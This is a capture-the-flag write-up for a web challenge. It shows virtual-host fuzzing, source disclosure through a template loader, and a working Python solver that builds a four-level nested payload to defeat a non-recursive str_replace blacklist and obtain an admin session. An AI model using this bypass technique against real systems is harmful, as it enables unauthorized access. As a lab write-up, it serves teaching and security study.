# Nested — RAITCTF Writeup

**Category:** Web · 200 pts
**Target:** `65.2.178.199:6508`
**Status:** Solved (flag accepted)

**Flag:** `RAITCTF{nested-9EHwaxuD5t50ubQCUF3SqiBvOoav1n9bg5lwRZ7ClFGb4CGGXM}`

The challenge gave only an IP — no zip, no description. The name "Nested" turned out to describe *every* layer: nested virtual hosts, nested directories, and finally a filter that is defeated with a nested payload.

---

## 1. Recon

A port scan showed only two open ports:

```
22/tcp    open  ssh
6508/tcp  open  http   Apache
```

`6508` is an Apache reverse proxy. Any request with the IP (or an unknown host) in the `Host` header returns a custom dark **"Not available"** 404 — padded with a random `ref:HEX` and a random `<!--…-->` comment so response length can't be used to fingerprint anything. That padding is a strong hint the interesting content lives on a **name-based virtual host**, not on the default one.

## 2. Nested layer 1 — virtual host discovery

Fuzzing the `Host` header with single-label names revealed three hidden vhosts:

```bash
curl -s -H 'Host: space'     http://65.2.178.199:6508/   # Space Portal
curl -s -H 'Host: esales'    http://65.2.178.199:6508/   # E-Sales Portal
curl -s -H 'Host: workshops' http://65.2.178.199:6508/   # Workshops Hub
```

This is why the admins said *"you won't be able to open it from the browser"* — a browser can't send `Host: space` to an IP. The portals themselves are static decoys; `space` is the one with depth.

## 3. Nested layer 2 — directory → template loader

Content discovery under `space` found several internal pages; the useful one was **`/skel`** (a "Template Catalogue"), and nested under it **`/skel/account`**, an **Account Portal / template viewer** that loads a file named by `?template=`:

```bash
curl -s -H 'Host: space' 'http://65.2.178.199:6508/skel/account?template=index.php'
```

`index.php` leaked two hints:

> HINT 1: Administrative controls are handled through a separate PHP interface. Look for the admin control page.
> HINT 2: Another PHP file exists that handles the protected admin endpoint. Find the admin control interface to inspect its processing logic.

Path traversal (`../`, `/etc/passwd`, `php://filter`, encoded variants) is all blocked — the loader only reads plain filenames in its own directory. But that's enough to read the hinted file.

## 4. Nested layer 3 — the filter (the breakthrough)

```bash
curl -s -H 'Host: space' 'http://65.2.178.199:6508/skel/account?template=admin_control.php'
```

![Live source disclosure of the processTemplate filter](../../writeup/assets/Web%20-%20nested/01-breakthrough-source-leak.png)

The disclosed source names the protected endpoint and the filter guarding it:

```php
// Endpoint: admin_control_panel_root_access_granted.php
function filter_a($value) {
    $value = str_replace('admin_control',  '', $value);
    $value = str_replace('control_panel',  '', $value);
    $value = str_replace('panel_root',     '', $value);
    $value = str_replace('root_access',    '', $value);
    $value = str_replace('access_granted', '', $value);
    return $value;
}
// filter_b, filter_c, filter_d are IDENTICAL to filter_a
function processTemplate($value) {
    $value = filter_a($value);
    $value = filter_b($value);
    $value = filter_c($value);
    $value = filter_d($value);   // => four passes total
    return $value;
}
```

The endpoint name `admin_control_panel_root_access_granted.php` is just the five blacklisted tokens **overlapped** (`admin_**control**_**panel**_**root**_**access**_granted`). Requesting it directly, or through the loader, returns `403 Access denied`. `processTemplate` is what blocks you from reaching it: it strips those tokens so you can never pass the name through.

**The bug:** `str_replace` is **non‑recursive**. When it deletes a match, the characters that close up around the gap are **not re‑scanned**. So a token can be *reconstructed at the junction*:

```php
str_replace('access_granted', '', 'access_access_grantedgranted')
// removes the inner 'access_granted' → 'access_' + 'granted' = 'access_granted'  ✅ survives
```

Wrap every token like that and one pass of the filter *rebuilds* the name instead of destroying it. Because the filter runs **four** passes (`filter_a..d`), the payload must be nested **four levels deep** so one layer is peeled per pass and the real endpoint name is what's left after the last pass.

## 5. Building the nested payload

Starting from the target name, take a one‑pass *pre‑image* four times (each level wraps every token in the junction‑reforming "bomb"). The result is a 191‑char string `X` where `processTemplate(X) == admin_control_panel_root_access_granted.php`:

```
aaaaadmin_controldmin_controldmin_controldmin_controldmin_control_pppppanel_root
anel_rootanel_rootanel_rootanel_root_aaaaaccess_grantedccess_grantedccess_granted
ccess_grantedccess_granted.php
```

## 6. Nested layer 4 — grant + redirect, and the catch

Sending `X` to the loader does **not** 403 — it returns a **302**:

```
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=…; HttpOnly; SameSite=Strict
Location: /skel/account?template=admin_control_panel_root_access_granted.php
```

The loader reconstructs the name, **grants admin in the PHP session**, and redirects to the (normally blocked) endpoint. The catch: the redirect target only returns the flag **if you carry the granted session cookie** — follow it without the cookie and you just get the 403 again. With a cookie jar + redirect follow, the real endpoint renders the flag:

![Live Access Granted page with the flag](../../writeup/assets/Web%20-%20nested/02-flag-access-granted.png)

```
RAITCTF{nested-9EHwaxuD5t50ubQCUF3SqiBvOoav1n9bg5lwRZ7ClFGb4CGGXM}
```

> Both screenshots above are real captures of the live server rendered in Chrome. Because the vhost only answers to `Host: space` (unreachable from a normal browser address bar), the pages were viewed through a tiny local proxy that rewrites the `Host` header and passes cookies/redirects straight through — the browser still does the real 302 + session dance against the live box.

## 7. Reproduce it

Full solver in [`scripts/solve.py`](scripts/solve.py) (`python -I scripts/solve.py`). Core logic:

```python
TOKENS = ["admin_control","control_panel","panel_root","root_access","access_granted"]

def f(s):                     # one filter pass
    for t in TOKENS: s = s.replace(t, "")
    return s

def preimage(o):              # X such that f(X) == o, via junction-reforming bombs
    out, i = "", 0
    while i < len(o):
        for t in TOKENS:
            if o.startswith(t, i):
                out += t[:1] + t + t[1:]; i += len(t); break
        else:
            out += o[i]; i += 1
    return out

payload = "admin_control_panel_root_access_granted.php"
for _ in range(4):            # four passes -> four levels
    payload = preimage(payload)

# 1) GET /skel/account?template=<payload>  -> 302 + PHPSESSID (admin granted)
# 2) follow Location WITH that cookie       -> Access Granted + flag
```

## Takeaways

- Name-based vhosts hide whole apps behind a `Host` header; always fuzz it.
- A blacklist built on **non‑recursive** `str_replace` is bypassable — deletions let adjacent characters re‑form the forbidden token. Nest once per pass.
- Authorization was **stateful**: reconstructing the name only *granted* the session; the flag needed the cookie carried through the redirect.
